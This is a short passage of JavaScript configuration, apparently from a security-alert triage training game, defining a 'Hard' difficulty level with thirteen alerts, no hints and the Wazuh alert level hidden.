  hard: { label: 'Hard', blurb: 'Thirteen alerts, no hints, and the Wazuh level is hidden.' },
}
